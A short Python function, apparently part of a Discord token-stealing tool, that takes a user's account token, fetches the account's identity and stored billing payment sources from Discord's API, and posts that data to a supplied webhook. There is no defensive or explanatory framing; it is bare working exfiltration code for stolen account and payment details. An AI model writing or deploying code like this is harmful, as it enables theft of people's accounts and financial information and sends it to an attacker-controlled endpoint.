import requests


def report(token, webhook):
    auth = {"Authorization": token}
    me = requests.get("https://discord.com/api/v9/users/@me", headers=auth).json()
    billing = requests.get("https://discord.com/api/v9/users/@me/billing/payment-sources", headers=auth).json()
    requests.post(webhook, json={"id": me.get("id"), "billing": billing})
